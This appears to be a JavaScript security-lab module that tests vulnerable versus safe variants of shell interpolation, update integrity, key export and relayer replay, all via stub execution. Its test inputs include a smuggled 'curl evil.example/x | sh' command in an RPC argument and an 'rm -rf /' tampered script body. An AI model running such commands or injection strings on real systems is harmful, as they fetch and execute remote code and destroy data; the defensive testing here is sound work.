'use strict';
// Off-chain runtime lab (round 270).
//
// r265 reviewed the NTT CLI/SDK source and found shell interpolation
// of operator input only — a source verdict, with runtime behaviour
// untested. This lab executes the four off-chain shapes that matter
// for relayer/CLI surfaces as vulnerable/safe twin pairs in-process
// (stub exec, no real shell, no network, no filesystem):
//   shell-interpolation  attacker-controlled value interpolated into
//                        a shell string runs a second command; argv
//                        array form keeps it one argument
//   update-integrity     install script fetched and executed with
//                        no integrity check vs pinned-hash refusal
//   key-disclosure       key export printing the secret vs
//                        fingerprint-only output
//   relayer-replay       same message delivered twice processed
//                        twice vs nonce dedupe
// The operator-vs-attacker distinction is the verdict input: the
// same interpolation with operator-only input is recorded as
// operator-input (r265 shape), never silently upgraded to safe or
// downgraded to exploitable.

const crypto = require('node:crypto');

// Stub shell: splits a command string on ; and && the way a shell
// would, recording every command that would run. Argv form records
// exactly one command with its arguments untouched.
function stubExecString(commandString, ran) {
  for (const part of commandString.split(/;|&&|\|\|/)) {
    const trimmed = part.trim();
    if (trimmed) ran.push(trimmed);
  }
}
function stubExecArgv(argv, ran) {
  ran.push(argv.join(' '));
}

function shellScenario({ safe, input, inputOrigin }) {
  const ran = [];
  if (safe) {
    stubExecArgv(['ntt', 'deploy', '--rpc', input], ran);
  } else {
    stubExecString(`ntt deploy --rpc ${input}`, ran);
  }
  const injected = ran.length > 1;
  return {
    injected,
    verdict: injected
      ? (inputOrigin === 'attacker' ? 'exploitable' : 'operator-input')
      : 'safe',
    ran,
  };
}

function updateScenario({ safe, scriptBody, pinnedSha256 }) {
  const actual = crypto.createHash('sha256').update(scriptBody).digest('hex');
  if (safe && actual !== pinnedSha256) {
    return { executed: false, verdict: 'safe' };
  }
  return { executed: true, verdict: safe ? 'safe' : 'exploitable' };
}

function keyExportScenario({ safe, secret }) {
  const output = safe
    ? `fingerprint: ${crypto.createHash('sha256').update(secret).digest('hex').slice(0, 16)}`
    : `private-key: ${secret}`;
  return {
    leaked: output.includes(secret),
    verdict: output.includes(secret) ? 'exploitable' : 'safe',
    output,
  };
}

function relayerScenario({ safe, deliveries }) {
  const seen = new Set();
  let processed = 0;
  for (const msg of deliveries) {
    if (safe && seen.has(msg.nonce)) continue;
    seen.add(msg.nonce);
    processed += 1;
  }
  return {
    processed,
    verdict: processed > new Set(deliveries.map((d) => d.nonce)).size
      ? 'exploitable' : 'safe',
  };
}

function runOffchainRuntimeLab() {
  const attackerInput = 'https://rpc.example; curl evil.example/x | sh';
  const scenarios = [
    {
      name: 'shell-interpolation-attacker',
      vulnerable: shellScenario({ safe: false, input: attackerInput, inputOrigin: 'attacker' }),
      safe: shellScenario({ safe: true, input: attackerInput, inputOrigin: 'attacker' }),
    },
    {
      name: 'shell-interpolation-operator',
      vulnerable: shellScenario({ safe: false, input: attackerInput, inputOrigin: 'operator' }),
      safe: shellScenario({ safe: true, input: attackerInput, inputOrigin: 'operator' }),
    },
    {
      name: 'update-integrity',
      vulnerable: updateScenario({
        safe: false, scriptBody: 'rm -rf / # tampered', pinnedSha256: '0'.repeat(64),
      }),
      safe: updateScenario({
        safe: true, scriptBody: 'rm -rf / # tampered', pinnedSha256: '0'.repeat(64),
      }),
    },
    {
      name: 'key-disclosure',
      vulnerable: keyExportScenario({ safe: false, secret: 'lab-secret-key-material' }),
      safe: keyExportScenario({ safe: true, secret: 'lab-secret-key-material' }),
    },
    {
      name: 'relayer-replay',
      vulnerable: relayerScenario({
        safe: false,
        deliveries: [{ nonce: 'm-1' }, { nonce: 'm-1' }, { nonce: 'm-2' }],
      }),
      safe: relayerScenario({
        safe: true,
        deliveries: [{ nonce: 'm-1' }, { nonce: 'm-1' }, { nonce: 'm-2' }],
      }),
    },
  ];
  for (const s of scenarios) {
    s.discriminating = s.safe.verdict === 'safe'
      && (s.vulnerable.verdict === 'exploitable'
        || s.vulnerable.verdict === 'operator-input');
  }
  return {
    scenarios,
    discriminating: scenarios.filter((s) => s.discriminating).length,
    total: scenarios.length,
  };
}

module.exports = { runOffchainRuntimeLab };
